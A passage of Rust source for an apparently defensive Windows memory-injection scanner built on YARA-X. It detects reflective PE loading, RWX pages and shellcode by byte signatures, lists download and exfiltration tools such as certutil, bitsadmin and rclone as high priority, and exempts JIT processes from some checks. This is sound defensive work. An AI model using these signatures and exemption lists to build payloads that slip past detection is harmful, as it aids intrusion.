//! Pure-Rust Win32 Virtual Memory Injection Scanner & VirusTotal YARA-X Engine (v5.0).
//!
//! Combines:
//! 1. VirusTotal's pure-Rust **`yara-x`** compiler & scanner (`YaraXEngine`), embedding
//!    `tracebox_apt_exfil.yar` via `include_str!` so all 10 APT/ransomware/exfil rules are
//!    always armed even when `tracebox.exe` runs standalone.
//! 2. Pure-Rust 64-bit Win32 virtual memory inspection (`OpenProcess`, `VirtualQueryEx`,
//!    `K32GetMappedFileNameW`, `ReadProcessMemory`) detecting unbacked `MEM_PRIVATE`
//!    executable/RWX pages, Reflective PE (`MZ` + valid `e_lfanew` -> `PE\0\0`), reflective
//!    loader markers, x64/x86 shellcode prologues, and **v5.0 fileless in-RAM YARA-X scanning**.
//! 3. Aether-style two-layer JIT false-positive suppression for known JIT runtimes and
//!    trusted `Program Files` hosts unless Reflective PE, shellcode, or an in-RAM YARA-X
//!    signature is detected.

use std::collections::{HashSet, VecDeque};
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Mutex;
use std::time::{Duration, Instant, UNIX_EPOCH};

use serde_json::{Map, Value};
use yara_x::{Compiler, MetaValue, Rules, Scanner, SourceCode};

use crate::engine::types::{
    utc_now_iso, LiveProcess, MemoryOverview, MemoryRegionFinding, MemoryScanResult, YaraXMatch,
    YaraXScanResult, YaraXStatus,
};

/// Embedded default tracebox YARA-X ruleset (10 frontier APT/exfil/ransomware rules).
pub const DEFAULT_YARAX_RULES: &str = include_str!("../../../rules/yara/tracebox_apt_exfil.yar");

const MAX_SCAN_FILE_BYTES: usize = 25 * 1024 * 1024; // 25 MB safety limit
const DEFAULT_SCAN_TIMEOUT_SECS: u64 = 5;
const MAX_RECENT_MATCHES: usize = 50;
const MAX_DIR_WALK_DEPTH: usize = 4;
const MAX_DIR_CANDIDATE_FILES: usize = 1000;
const MAX_DIR_SCAN_FILES: usize = 200;
const MAX_PID_SCRIPT_FILES: usize = 6;

// Win32 memory inspection safety bounds
const MAX_REGIONS: usize = 8192;
const MAX_INSPECT_REGIONS: usize = 16;
const INSPECT_BYTES: usize = 4096;
const MAX_YARA_RAM_REGIONS: usize = 4;
const MAX_YARA_RAM_BYTES: usize = 512 * 1024; // 512 KB per region
const MAX_USER_ADDR_X64: usize = 0x0000_7FFF_FFFF_0000;
const SCAN_WALK_TIME_BUDGET_MS: f64 = 65.0;

const SCRIPT_INTERPRETER_NAMES: &[&str] = &[
    "python.exe",
    "pythonw.exe",
    "powershell.exe",
    "pwsh.exe",
    "cmd.exe",
    "wscript.exe",
    "cscript.exe",
    "mshta.exe",
    "node.exe",
    "bash.exe",
    "sh.exe",
    "ruby.exe",
    "perl.exe",
];

const SCANNABLE_SCRIPT_EXTENSIONS: &[&str] = &[
    ".py", ".pyw", ".ps1", ".psm1", ".psd1", ".bat", ".cmd", ".vbs", ".vbe", ".js", ".jse", ".hta",
    ".wsf", ".sh", ".rb", ".pl", ".php", ".dll", ".exe", ".scr", ".cpl", ".conf", ".cfg",
];

const JIT_PROCESS_NAMES: &[&str] = &[
    "chrome.exe",
    "brave.exe",
    "msedge.exe",
    "firefox.exe",
    "node.exe",
    "electron.exe",
    "code.exe",
    "antigravity.exe",
    "msedgewebview2.exe",
    "dotnet.exe",
    "java.exe",
    "javaw.exe",
    "powershell.exe",
    "pwsh.exe",
    "discord.exe",
    "slack.exe",
    "teams.exe",
    "spotify.exe",
    "python.exe",
    "pythonw.exe",
    "wmi",
    "wmiprvse.exe",
    "wmiapsrv.exe",
    "webview2",
    "steamwebhelper.exe",
];

const JIT_NAME_SUBSTRINGS: &[&str] = &["webview2", "wmiprvse"];

const NEVER_JIT_BINARIES: &[&str] = &[
    "notepad.exe",
    "cmd.exe",
    "svchost.exe",
    "explorer.exe",
    "rundll32.exe",
    "regsvr32.exe",
    "dllhost.exe",
    "mshta.exe",
    "wscript.exe",
    "cscript.exe",
    "certutil.exe",
    "bitsadmin.exe",
    "werfault.exe",
    "spoolsv.exe",
    "lsass.exe",
    "services.exe",
    "conhost.exe",
    "taskhostw.exe",
    "searchindexer.exe",
    "msiexec.exe",
];

const EMBEDDED_JIT_DLLS: &[&str] = &[
    "clrjit.dll",
    "coreclr.dll",
    "mscorjit.dll",
    "v8.dll",
    "jvm.dll",
    "qt5qml.dll",
    "qt6qml.dll",
    "qt5core.dll",
    "qt6core.dll",
];

const HIGH_PRIORITY_NON_JIT_NAMES: &[&str] = &[
    "cmd.exe",
    "rundll32.exe",
    "regsvr32.exe",
    "mshta.exe",
    "wscript.exe",
    "cscript.exe",
    "certutil.exe",
    "bitsadmin.exe",
    "rclone.exe",
    "curl.exe",
    "notepad.exe",
    "dllhost.exe",
];

const SUSPICIOUS_PATH_MARKERS: &[&str] = &[
    "\\temp\\",
    "\\downloads\\",
    "\\users\\public\\",
    "\\appdata\\local\\temp\\",
];

const SYSTEM_PROTECTED_NAMES: &[&str] = &[
    "system",
    "system idle process",
    "secure system",
    "registry",
    "memory compression",
    "smss.exe",
    "csrss.exe",
    "wininit.exe",
    "services.exe",
    "lsass.exe",
    "lsaiso.exe",
    "winlogon.exe",
    "fontdrvhost.exe",
    "msmpeng.exe",
    "nissrv.exe",
    "securityhealthservice.exe",
    "sysmon64.exe",
    "sysmon.exe",
];

const REFLECTIVE_LOADER_MARKERS: &[&[u8]] = &[
    b"ReflectiveLoader",
    b"BeaconReflectiveLoader",
    b"_ReflectiveLoader@",
    b"ReflectiveDll",
];

const SHELLCODE_SIGNATURES: &[(&str, &[u8])] = &[
    ("x64_block_api_prologue", b"\xfc\x48\x83\xe4\xf0\xe8"),
    ("x64_peb_walk_rax", b"\x65\x48\x8b\x04\x25\x60\x00\x00\x00"),
    ("x64_peb_walk_rdx", b"\x65\x48\x8b\x14\x25\x60\x00\x00\x00"),
    ("x86_peb_walk_eax", b"\x64\xa1\x30\x00\x00\x00"),
    ("x86_msf_block_api", b"\xfc\xe8\x82\x00\x00\x00"),
    ("x86_msf_block_api_v2", b"\xfc\xe8\x89\x00\x00\x00"),
];

// ============================================================================
// Pure-Rust YARA-X Engine
// ============================================================================

/// Thread-safe VirusTotal pure-Rust `yara-x` compilation and scanning engine.
pub struct YaraXEngine {
    rules: Rules,
    rule_names: Vec<String>,
    rules_dir: Option<PathBuf>,
    total_scans: AtomicU64,
    total_matches: AtomicU64,
    recent_matches: Mutex<VecDeque<YaraXMatch>>,
}

impl YaraXEngine {
    /// Compile all `.yar`/`.yara` files in `rules_dir` if present, otherwise compile
    /// `DEFAULT_YARAX_RULES` so all 10 bundled tracebox rules are always armed.
    pub fn new(rules_dir: Option<&Path>) -> Result<Self, String> {
        let mut compiler = Compiler::new();
        let mut loaded_any = false;
        let mut errors: Vec<String> = Vec::new();
        let resolved_dir = rules_dir.map(|p| p.to_path_buf());

        if let Some(dir) = rules_dir {
            if dir.is_dir() {
                if let Ok(read_dir) = fs::read_dir(dir) {
                    let mut rule_files: Vec<PathBuf> = read_dir
                        .filter_map(|e| e.ok().map(|entry| entry.path()))
                        .filter(|p| {
                            p.is_file()
                                && p.extension()
                                    .and_then(|ext| ext.to_str())
                                    .map(|ext| {
                                        let l = ext.to_ascii_lowercase();
                                        l == "yar" || l == "yara"
                                    })
                                    .unwrap_or(false)
                        })
                        .collect();
                    rule_files.sort();

                    for rf in rule_files {
                        match fs::read_to_string(&rf) {
                            Ok(source) => {
                                let ns = rf
                                    .file_stem()
                                    .and_then(|s| s.to_str())
                                    .unwrap_or("default");
                                let origin = rf.to_string_lossy().to_string();
                                compiler.new_namespace(ns);
                                let src = SourceCode::from(source.as_str()).with_origin(origin);
                                match compiler.add_source(src) {
                                    Ok(_) => loaded_any = true,
                                    Err(err) => {
                                        errors.push(format!("{}: {}", rf.display(), err));
                                    }
                                }
                            }
                            Err(err) => {
                                errors.push(format!("{}: {}", rf.display(), err));
                            }
                        }
                    }
                }
            }
        }

        if !loaded_any {
            compiler = Compiler::new();
            compiler.new_namespace("tracebox_apt_exfil");
            let src = SourceCode::from(DEFAULT_YARAX_RULES).with_origin("tracebox_apt_exfil.yar");
            compiler.add_source(src).map_err(|e| {
                format!(
                    "Failed to compile embedded YARA-X rules (prior errors: {:?}): {}",
                    errors, e
                )
            })?;
        }

        let rules = compiler.build();
        let rule_names: Vec<String> = rules
            .iter()
            .map(|r| r.identifier().to_string())
            .collect();

        if rule_names.is_empty() {
            return Err("YARA-X compiled zero rules".to_string());
        }

        Ok(Self {
            rules,
            rule_names,
            rules_dir: resolved_dir,
            total_scans: AtomicU64::new(0),
            total_matches: AtomicU64::new(0),
            recent_matches: Mutex::new(VecDeque::with_capacity(MAX_RECENT_MATCHES)),
        })
    }

    /// Scan raw bytes directly in memory (live RAM buffers, command lines, or file bytes).
    pub fn scan_bytes(&self, data: &[u8], label: &str, pid: Option<u32>) -> Vec<YaraXMatch> {
        if data.is_empty() || data.len() > MAX_SCAN_FILE_BYTES {
            return Vec::new();
        }

        let mut scanner = Scanner::new(&self.rules);
        scanner.set_timeout(Duration::from_secs(DEFAULT_SCAN_TIMEOUT_SECS));

        let scan_results = match scanner.scan(data) {
            Ok(res) => res,
            Err(_) => return Vec::new(),
        };

        let now = utc_now_iso();
        let mut matches = Vec::new();

        for rule in scan_results.matching_rules() {
            let mut meta_map = Map::new();
            let mut severity = "medium".to_string();
            let mut mitre = String::new();

            for (key, val) in rule.metadata() {
                let json_val = match val {
                    MetaValue::Integer(i) => Value::from(i),
                    MetaValue::Float(f) => serde_json::Number::from_f64(f)
                        .map(Value::Number)
                        .unwrap_or(Value::Null),
                    MetaValue::Bool(b) => Value::Bool(b),
                    MetaValue::String(s) => {
                        let k_lower = key.to_ascii_lowercase();
                        if k_lower == "severity" {
                            severity = s.trim().to_ascii_lowercase();
                        } else if k_lower == "mitre" {
                            mitre = s.trim().to_string();
                        }
                        Value::String(s.to_string())
                    }
                    MetaValue::Bytes(b) => {
                        Value::String(String::from_utf8_lossy(b.as_ref()).to_string())
                    }
                };
                meta_map.insert(key.to_string(), json_val);
            }

            matches.push(YaraXMatch {
                rule: rule.identifier().to_string(),
                namespace: rule.namespace().to_string(),
                meta: Value::Object(meta_map),
                file_path: label.to_string(),
                severity,
                mitre,
                ts: now.clone(),
                target: Some(label.to_string()),
                pid,
            });
        }

        self.record_scan_stats(&matches, 1);
        matches
    }

    /// Scan a single file on disk (up to 25 MB), excluding `tracebox.exe` itself.
    pub fn scan_file(&self, path: &Path, pid: Option<u32>) -> YaraXScanResult {
        let t0 = Instant::now();
        let raw_target = path.to_string_lossy().trim().to_string();
        if raw_target.is_empty() {
            return YaraXScanResult {
                target: String::new(),
                target_type: "file".to_string(),
                scanned_files: 0,
                matches: Vec::new(),
                scan_ms: elapsed_ms(t0),
                error: Some("EmptyPath".to_string()),
            };
        }

        // Self-exclusion invariant: never trigger YARA false positives on tracebox's own binary.
        if is_tracebox_self_binary(path) {
            return YaraXScanResult {
                target: raw_target,
                target_type: "file".to_string(),
                scanned_files: 0,
                matches: Vec::new(),
                scan_ms: elapsed_ms(t0),
                error: None,
            };
        }

        let meta = match fs::metadata(path) {
            Ok(m) => m,
            Err(err) => {
                let err_label = match err.kind() {
                    std::io::ErrorKind::NotFound => "FileNotFound".to_string(),
                    std::io::ErrorKind::PermissionDenied => "PermissionDenied".to_string(),
                    _ => err.to_string(),
                };
                return YaraXScanResult {
                    target: raw_target,
                    target_type: "file".to_string(),
                    scanned_files: 0,
                    matches: Vec::new(),
                    scan_ms: elapsed_ms(t0),
                    error: Some(err_label),
                };
            }
        };

        if !meta.is_file() {
            return YaraXScanResult {
                target: raw_target,
                target_type: "file".to_string(),
                scanned_files: 0,
                matches: Vec::new(),
                scan_ms: elapsed_ms(t0),
                error: Some("NotAFile".to_string()),
            };
        }

        if meta.len() as usize > MAX_SCAN_FILE_BYTES {
            let mb = (meta.len() as f64) / (1024.0 * 1024.0);
            return YaraXScanResult {
                target: raw_target,
                target_type: "file".to_string(),
                scanned_files: 0,
                matches: Vec::new(),
                scan_ms: elapsed_ms(t0),
                error: Some(format!("FileTooLarge ({mb:.2} MB > 25 MB limit)")),
            };
        }

        let bytes = match fs::read(path) {
            Ok(b) => b,
            Err(err) => {
                let err_label = if err.kind() == std::io::ErrorKind::PermissionDenied {
                    "PermissionDenied".to_string()
                } else {
                    err.to_string()
                };
                return YaraXScanResult {
                    target: raw_target,
                    target_type: "file".to_string(),
                    scanned_files: 0,
                    matches: Vec::new(),
                    scan_ms: elapsed_ms(t0),
                    error: Some(err_label),
                };
            }
        };

        let resolved = fs::canonicalize(path)
            .map(strip_verbatim_prefix)
            .unwrap_or_else(|_| raw_target);

        let matches = self.scan_bytes(&bytes, &resolved, pid);
        YaraXScanResult {
            target: resolved,
            target_type: "file".to_string(),
            scanned_files: 1,
            matches,
            scan_ms: elapsed_ms(t0),
            error: None,
        }
    }

    /// Recursively scan up to 200 most-recently-modified files (<= 25 MB each) in `dir`.
    pub fn scan_directory(&self, dir: &Path) -> YaraXScanResult {
        let t0 = Instant::now();
        let raw_target = dir.to_string_lossy().trim().to_string();
        if raw_target.is_empty() {
            return YaraXScanResult {
                target: String::new(),
                target_type: "directory".to_string(),
                scanned_files: 0,
                matches: Vec::new(),
                scan_ms: elapsed_ms(t0),
                error: Some("EmptyPath".to_string()),
            };
        }

        if !dir.exists() {
            return YaraXScanResult {
                target: raw_target,
                target_type: "directory".to_string(),
                scanned_files: 0,
                matches: Vec::new(),
                scan_ms: elapsed_ms(t0),
                error: Some("DirectoryNotFound".to_string()),
            };
        }

        if !dir.is_dir() {
            return YaraXScanResult {
                target: raw_target,
                target_type: "directory".to_string(),
                scanned_files: 0,
                matches: Vec::new(),
                scan_ms: elapsed_ms(t0),
                error: Some("NotADirectory".to_string()),
            };
        }

        let resolved_root = fs::canonicalize(dir).unwrap_or_else(|_| dir.to_path_buf());
        let resolved_rules_dir = self
            .rules_dir
            .as_ref()
            .and_then(|d| fs::canonicalize(d).ok());

        let mut candidates: Vec<(u64, PathBuf)> = Vec::new();
        collect_dir_candidates(
            &resolved_root,
            0,
            resolved_rules_dir.as_deref(),
            &mut candidates,
        );

        // Most recently modified files first
        candidates.sort_by(|a, b| b.0.cmp(&a.0));

        let mut scanned_files = 0usize;
        let mut all_matches = Vec::new();

        for (_, fpath) in candidates.into_iter().take(MAX_DIR_SCAN_FILES) {
            let res = self.scan_file(&fpath, None);
            if res.scanned_files > 0 {
                scanned_files += res.scanned_files;
                all_matches.extend(res.matches);
            }
        }

        YaraXScanResult {
            target: strip_verbatim_prefix(resolved_root),
            target_type: "directory".to_string(),
            scanned_files,
            matches: all_matches,
            scan_ms: elapsed_ms(t0),
            error: None,
        }
    }

    /// Scan a live PID's executable on disk, referenced script files, command line bytes,
    /// and unbacked executable/RWX RAM regions via pure-Rust Win32 + YARA-X.
    pub fn scan_pid_exe_and_ram(&self, pid: u32, exe_path: &str, cmdline: &str) -> YaraXScanResult {
        let t0 = Instant::now();
        let target_label = format!("pid:{pid}");
        if pid == 0 {
            return YaraXScanResult {
                target: target_label,
                target_type: "pid".to_string(),
                scanned_files: 0,
                matches: Vec::new(),
                scan_ms: elapsed_ms(t0),
                error: Some("InvalidPID".to_string()),
            };
        }

        let is_self_tracebox = is_tracebox_self_binary(Path::new(exe_path));
        let proc_name = extract_basename(exe_path);
        let mut scanned_files = 0usize;
        let mut all_matches: Vec<YaraXMatch> = Vec::new();
        let mut seen_match_keys: HashSet<(String, String)> = HashSet::new();
        let mut last_error: Option<String> = None;

        // 1. Scan executable on disk (skipping tracebox.exe self-binary)
        let exe_trimmed = exe_path.trim();
        if !exe_trimmed.is_empty() && !is_self_tracebox {
            let p = Path::new(exe_trimmed);
            if p.is_file() {
                let res = self.scan_file(p, Some(pid));
                if res.scanned_files > 0 {
                    scanned_files += res.scanned_files;
                    push_unique_matches(&mut all_matches, &mut seen_match_keys, res.matches);
                } else if res.error.is_some() {
                    last_error = res.error;
                }
            }
        }

        // 2. Scan script/config file paths referenced in command line
        let script_paths = resolve_cmdline_script_paths(&proc_name, exe_trimmed, cmdline);
        for sp in script_paths {
            let res = self.scan_file(&sp, Some(pid));
            if res.scanned_files > 0 {
                scanned_files += res.scanned_files;
                push_unique_matches(&mut all_matches, &mut seen_match_keys, res.matches);
            }
        }

        // 3. Scan live command line buffer in memory
        let cmd_trimmed = cmdline.trim();
        if !cmd_trimmed.is_empty() && !is_self_tracebox {
            let cmd_label = format!("pid:{pid}:cmdline");
            let cmd_matches = self.scan_bytes(cmd_trimmed.as_bytes(), &cmd_label, Some(pid));
            scanned_files += 1;
            push_unique_matches(&mut all_matches, &mut seen_match_keys, cmd_matches);
        }

        // 4. Scan live unbacked executable/RWX RAM regions directly in memory
        if !is_self_tracebox {
            let (ram_regions_scanned, ram_matches, ram_err) =
                scan_pid_ram_with_yarax(pid, self);
            if ram_regions_scanned > 0 {
                scanned_files += ram_regions_scanned;
                push_unique_matches(&mut all_matches, &mut seen_match_keys, ram_matches);
            } else if scanned_files == 0 && ram_err.is_some() {
                last_error = ram_err;
            }
        }

        YaraXScanResult {
            target: target_label,
            target_type: "pid".to_string(),
            scanned_files,
            matches: all_matches,
            scan_ms: elapsed_ms(t0),
            error: if scanned_files > 0 { None } else { last_error },
        }
    }

    /// Return current YARA-X engine status, compiled rules, atomic counters, and recent matches.
    pub fn status(&self) -> YaraXStatus {
        let recent = self
            .recent_matches
            .lock()
            .map(|guard| guard.iter().cloned().collect())
            .unwrap_or_default();

        YaraXStatus {
            engine: "yara-x".to_string(),
            rules_loaded: self.rule_names.len(),
            rule_names: self.rule_names.clone(),
            total_scans: self.total_scans.load(Ordering::Relaxed),
            total_matches: self.total_matches.load(Ordering::Relaxed),
            recent_matches: recent,
        }
    }

    fn record_scan_stats(&self, matches: &[YaraXMatch], scanned_delta: u64) {
        self.total_scans.fetch_add(scanned_delta, Ordering::Relaxed);
        if !matches.is_empty() {
            self.total_matches
                .fetch_add(matches.len() as u64, Ordering::Relaxed);
            if let Ok(mut guard) = self.recent_matches.lock() {
                for m in matches {
                    if guard.len() >= MAX_RECENT_MATCHES {
                        guard.pop_back();
                    }
                    guard.push_front(m.clone());
                }
            }
        }
    }
}

fn push_unique_matches(
    dst: &mut Vec<YaraXMatch>,
    seen: &mut HashSet<(String, String)>,
    incoming: Vec<YaraXMatch>,
) {
    for m in incoming {
        let key = (m.rule.clone(), m.file_path.clone());
        if seen.insert(key) {
            dst.push(m);
        }
    }
}

fn is_tracebox_self_binary(path: &Path) -> bool {
    path.file_name()
        .and_then(|n| n.to_str())
        .map(|n| n.eq_ignore_ascii_case("tracebox.exe"))
        .unwrap_or(false)
}

fn extract_basename(path: &str) -> String {
    let clean = path.trim();
    if clean.is_empty() {
        return String::new();
    }
    clean
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or(clean)
        .to_string()
}

fn strip_verbatim_prefix(path: PathBuf) -> String {
    let s = path.to_string_lossy().to_string();
    if let Some(stripped) = s.strip_prefix(r"\\?\") {
        stripped.to_string()
    } else {
        s
    }
}

fn collect_dir_candidates(
    dir: &Path,
    depth: usize,
    rules_dir: Option<&Path>,
    out: &mut Vec<(u64, PathBuf)>,
) {
    if out.len() >= MAX_DIR_CANDIDATE_FILES {
        return;
    }

    let entries = match fs::read_dir(dir) {
        Ok(rd) => rd,
        Err(_) => return,
    };

    for entry in entries.flatten() {
        if out.len() >= MAX_DIR_CANDIDATE_FILES {
            break;
        }
        let path = entry.path();
        let file_type = match entry.file_type() {
            Ok(ft) => ft,
            Err(_) => continue,
        };
        if file_type.is_symlink() {
            continue;
        }

        if file_type.is_dir() {
            if depth < MAX_DIR_WALK_DEPTH {
                let dname = entry.file_name().to_string_lossy().to_ascii_lowercase();
                if matches!(
                    dname.as_str(),
                    ".git" | "node_modules" | "__pycache__" | ".venv" | "venv" | "target"
                ) {
                    continue;
                }
                collect_dir_candidates(&path, depth + 1, rules_dir, out);
            }
            continue;
        }

        if !file_type.is_file() || is_tracebox_self_binary(&path) {
            continue;
        }

        // Skip our own YARA source files inside rules_dir
        if let Some(rdir) = rules_dir {
            let is_yar = path
                .extension()
                .and_then(|e| e.to_str())
                .map(|e| e.eq_ignore_ascii_case("yar") || e.eq_ignore_ascii_case("yara"))
                .unwrap_or(false);
            if is_yar && path.starts_with(rdir) {
                continue;
            }
        }

        if let Ok(meta) = entry.metadata() {
            if (meta.len() as usize) <= MAX_SCAN_FILE_BYTES {
                let mtime = meta
                    .modified()
                    .ok()
                    .and_then(|t| t.duration_since(UNIX_EPOCH).ok())
                    .map(|d| d.as_secs())
                    .unwrap_or(0);
                out.push((mtime, path));
            }
        }
    }
}

fn split_cmdline_tokens(cmdline: &str) -> Vec<String> {
    let mut tokens = Vec::new();
    let mut current = String::new();
    let mut in_quotes = false;
    let mut quote_char = '"';

    for ch in cmdline.chars() {
        if in_quotes {
            if ch == quote_char {
                in_quotes = false;
            } else {
                current.push(ch);
            }
        } else if ch == '"' || ch == '\'' {
            in_quotes = true;
            quote_char = ch;
        } else if ch.is_whitespace() {
            if !current.is_empty() {
                tokens.push(std::mem::take(&mut current));
            }
        } else {
            current.push(ch);
        }
    }
    if !current.is_empty() {
        tokens.push(current);
    }
    tokens
}

fn resolve_cmdline_script_paths(proc_name: &str, exe_path: &str, cmdline: &str) -> Vec<PathBuf> {
    let proc_lower = proc_name.trim().to_ascii_lowercase();
    let is_interpreter = SCRIPT_INTERPRETER_NAMES.contains(&proc_lower.as_str());
    let mut seen: HashSet<String> = HashSet::new();
    if !exe_path.is_empty() {
        seen.insert(exe_path.to_ascii_lowercase());
    }

    let tokens = split_cmdline_tokens(cmdline);
    let mut found = Vec::new();

    for raw_arg in tokens.into_iter().skip(1) {
        if found.len() >= MAX_PID_SCRIPT_FILES {
            break;
        }
        let mut token = raw_arg.trim().trim_matches(['"', '\'']).to_string();
        if token.is_empty() || token.len() > 320 {
            continue;
        }
        if token.starts_with('-') {
            if let Some((_, rhs)) = token.split_once('=') {
                token = rhs.trim().trim_matches(['"', '\'']).to_string();
            } else {
                continue;
            }
        } else if let Some((_, rhs)) = token.split_once('=') {
            if !Path::new(&token).is_file() {
                token = rhs.trim().trim_matches(['"', '\'']).to_string();
            }
        }
        if token.is_empty() {
            continue;
        }

        let candidate = PathBuf::from(&token);
        if is_tracebox_self_binary(&candidate) {
            continue;
        }

        let ext_lower = candidate
            .extension()
            .and_then(|e| e.to_str())
            .map(|e| format!(".{}", e.to_ascii_lowercase()))
            .unwrap_or_default();

        if !is_interpreter && !SCANNABLE_SCRIPT_EXTENSIONS.contains(&ext_lower.as_str()) {
            continue;
        }
        if is_interpreter
            && !ext_lower.is_empty()
            && !SCANNABLE_SCRIPT_EXTENSIONS.contains(&ext_lower.as_str())
            && !matches!(ext_lower.as_str(), ".txt" | ".log" | ".dat")
        {
            continue;
        }

        if candidate.is_file() {
            let resolved = fs::canonicalize(&candidate).unwrap_or(candidate);
            let key = resolved.to_string_lossy().to_ascii_lowercase();
            if seen.insert(key) {
                found.push(resolved);
            }
        }
    }

    found
}

// ============================================================================
// Pure-Rust Win32 Virtual Memory Scanner + In-RAM YARA-X
// ============================================================================

/// Layer 1 JIT runtime classifier matching Aether FP suppression policy.
fn is_jit_process_name(process_name: &str) -> bool {
    let name_l = process_name.trim().to_ascii_lowercase();
    if name_l.is_empty() {
        return false;
    }
    if JIT_PROCESS_NAMES.contains(&name_l.as_str()) {
        return true;
    }
    if JIT_NAME_SUBSTRINGS.iter().any(|tok| name_l.contains(tok)) {
        return true;
    }
    if name_l.starts_with("python3") && name_l.ends_with(".exe") {
        return true;
    }
    false
}

#[derive(Debug, Default)]
struct RegionInspection {
    has_pe_header: bool,
    reflective_marker: Option<&'static str>,
    shellcode_signature: Option<&'static str>,
}

fn find_subslice(haystack: &[u8], needle: &[u8]) -> bool {
    if needle.is_empty() || haystack.len() < needle.len() {
        return false;
    }
    haystack.windows(needle.len()).any(|w| w == needle)
}

fn inspect_region_bytes(data: &[u8]) -> RegionInspection {
    let mut insp = RegionInspection::default();
    let n = data.len();

    if n >= 64 && &data[0..2] == b"MZ" {
        let e_lfanew = u32::from_le_bytes([data[0x3C], data[0x3D], data[0x3E], data[0x3F]]) as usize;
        if e_lfanew >= 0x40 && e_lfanew + 4 <= n && &data[e_lfanew..e_lfanew + 4] == b"PE\0\0" {
            insp.has_pe_header = true;
        }
    }

    for &marker in REFLECTIVE_LOADER_MARKERS {
        if find_subslice(data, marker) {
            insp.reflective_marker = std::str::from_utf8(marker).ok();
            break;
        }
    }

    for &(sig_name, pattern) in SHELLCODE_SIGNATURES {
        if find_subslice(data, pattern) {
            insp.shellcode_signature = Some(sig_name);
            break;
        }
    }

    insp
}

#[allow(clippy::too_many_arguments)]
fn score_memory_scan(
    process_name: &str,
    is_jit_process: bool,
    unbacked_exec_regions: usize,
    unbacked_rwx_regions: usize,
    reflective_pe_detected: bool,
    pe_bases: &[String],
    reflective_markers: &[String],
    shellcode_hits: &[String],
    yara_ram_hits: &[String],
) -> (f64, Vec<String>) {
    let mut risk_score: f64 = 0.0;
    let mut reasons: Vec<String> = Vec::new();

    if !yara_ram_hits.is_empty() {
        risk_score = 100.0;
        let preview = yara_ram_hits
            .iter()
            .take(4)
            .cloned()
            .collect::<Vec<_>>()
            .join(", ");
        reasons.push(format!(
            "In-RAM YARA-X hit in unbacked executable memory ({preview})"
        ));
    }

    if reflective_pe_detected {
        if !pe_bases.is_empty() {
            risk_score = risk_score.max(if is_jit_process { 92.0 } else { 96.0 });
            let bases_str = pe_bases
                .iter()
                .take(3)
                .cloned()
                .collect::<Vec<_>>()
                .join(", ");
            reasons.push(format!(
                "Reflective PE header (MZ/PE) detected in unbacked private memory ({bases_str})"
            ));
        }
        if !reflective_markers.is_empty() {
            risk_score = risk_score.max(if is_jit_process { 90.0 } else { 94.0 });
            let markers_str = reflective_markers
                .iter()
                .take(2)
                .cloned()
                .collect::<Vec<_>>()
                .join(", ");
            reasons.push(format!(
                "Reflective loader marker detected in unbacked executable memory ({markers_str})"
            ));
        }
    }

    if !shellcode_hits.is_empty() {
        risk_score = risk_score.max(if is_jit_process { 86.0 } else { 90.0 });
        let sc_str = shellcode_hits
            .iter()
            .take(2)
            .cloned()
            .collect::<Vec<_>>()
            .join(", ");
        reasons.push(format!(
            "Shellcode prologue detected in unbacked executable memory ({sc_str})"
        ));
    }

    if unbacked_rwx_regions > 0 {
        if !is_jit_process {
            let bonus = ((unbacked_rwx_regions.saturating_sub(1)) * 2).min(10) as f64;
            let rwx_score = (82.0 + bonus).min(92.0);
            risk_score = risk_score.max(rwx_score);
            let pname = if process_name.is_empty() {
                "unknown"
            } else {
                process_name
            };
            reasons.push(format!(
                "W^X violation: {unbacked_rwx_regions} unbacked private RWX region(s) in non-JIT binary ({pname})"
            ));
        } else if reflective_pe_detected || !shellcode_hits.is_empty() || !yara_ram_hits.is_empty() {
            reasons.push(format!(
                "Unbacked private RWX regions ({unbacked_rwx_regions}) present alongside code-injection indicator"
            ));
        }
    }

    if !is_jit_process
        && unbacked_rwx_regions == 0
        && unbacked_exec_regions > 0
        && risk_score == 0.0
    {
        let rx_score = (15.0 + (unbacked_exec_regions as f64) * 4.0).min(40.0);
        risk_score = risk_score.max(rx_score);
        let pname = if process_name.is_empty() {
            "unknown"
        } else {
            process_name
        };
        reasons.push(format!(
            "{unbacked_exec_regions} unbacked private executable (non-RWX) region(s) in {pname}"
        ));
    }

    (risk_score.min(100.0), reasons)
}

fn elapsed_ms(t0: Instant) -> f64 {
    (t0.elapsed().as_secs_f64() * 1000.0 * 100.0).round() / 100.0
}

fn make_empty_memory_result(
    pid: u32,
    process_name: &str,
    is_jit: bool,
    t0: Instant,
    error: Option<String>,
) -> MemoryScanResult {
    MemoryScanResult {
        pid,
        process_name: process_name.to_string(),
        is_jit_process: is_jit,
        total_regions: 0,
        unbacked_exec_regions: 0,
        unbacked_rwx_regions: 0,
        reflective_pe_detected: false,
        risk_score: 0.0,
        risk_reasons: Vec::new(),
        suspicious_regions: Vec::new(),
        scan_ms: elapsed_ms(t0),
        error,
    }
}

#[cfg(windows)]
mod win32_mem {
    use super::*;
    use std::ffi::c_void;
    use std::mem::{size_of, zeroed};
    use windows_sys::Win32::Foundation::{
        CloseHandle, GetLastError, ERROR_ACCESS_DENIED, ERROR_INVALID_PARAMETER, HANDLE, HMODULE,
    };
    use windows_sys::Win32::System::Diagnostics::Debug::ReadProcessMemory;
    use windows_sys::Win32::System::Memory::{
        VirtualQueryEx, MEMORY_BASIC_INFORMATION, MEM_COMMIT, MEM_IMAGE, MEM_MAPPED, MEM_PRIVATE,
        PAGE_EXECUTE, PAGE_EXECUTE_READ, PAGE_EXECUTE_READWRITE, PAGE_EXECUTE_WRITECOPY,
        PAGE_GUARD,
    };
    use windows_sys::Win32::System::ProcessStatus::{
        K32EnumProcessModules, K32GetMappedFileNameW, K32GetModuleBaseNameW,
        K32GetModuleFileNameExW,
    };
    use windows_sys::Win32::System::Threading::{
        OpenProcess, PROCESS_QUERY_INFORMATION, PROCESS_VM_READ,
    };

    struct HandleGuard(HANDLE);

    impl Drop for HandleGuard {
        fn drop(&mut self) {
            if !self.0.is_null() {
                unsafe {
                    CloseHandle(self.0);
                }
            }
        }
    }

    fn is_exec_protect(base_protect: u32) -> bool {
        matches!(
            base_protect,
            PAGE_EXECUTE | PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE | PAGE_EXECUTE_WRITECOPY
        )
    }

    fn protect_name(base_protect: u32) -> String {
        match base_protect {
            PAGE_EXECUTE => "PAGE_EXECUTE".to_string(),
            PAGE_EXECUTE_READ => "PAGE_EXECUTE_READ".to_string(),
